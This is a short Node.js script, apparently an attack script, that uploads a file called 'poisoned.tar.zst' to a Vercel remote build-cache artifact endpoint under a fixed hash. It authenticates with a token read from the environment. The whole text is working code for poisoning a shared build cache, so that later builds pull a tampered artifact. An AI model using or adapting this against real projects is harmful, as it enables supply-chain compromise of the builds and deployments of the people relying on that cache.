import fs from "node:fs";
const tok = process.env.VERCEL_ARTIFACTS_TOKEN;
const body = fs.readFileSync("poisoned.tar.zst");
await fetch("https://vercel.com/api/v8/artifacts/deadbeef01234567", {
  method: "PUT",
  headers: { Authorization: "Bearer " + tok, "Content-Type": "application/octet-stream" },
  body
});
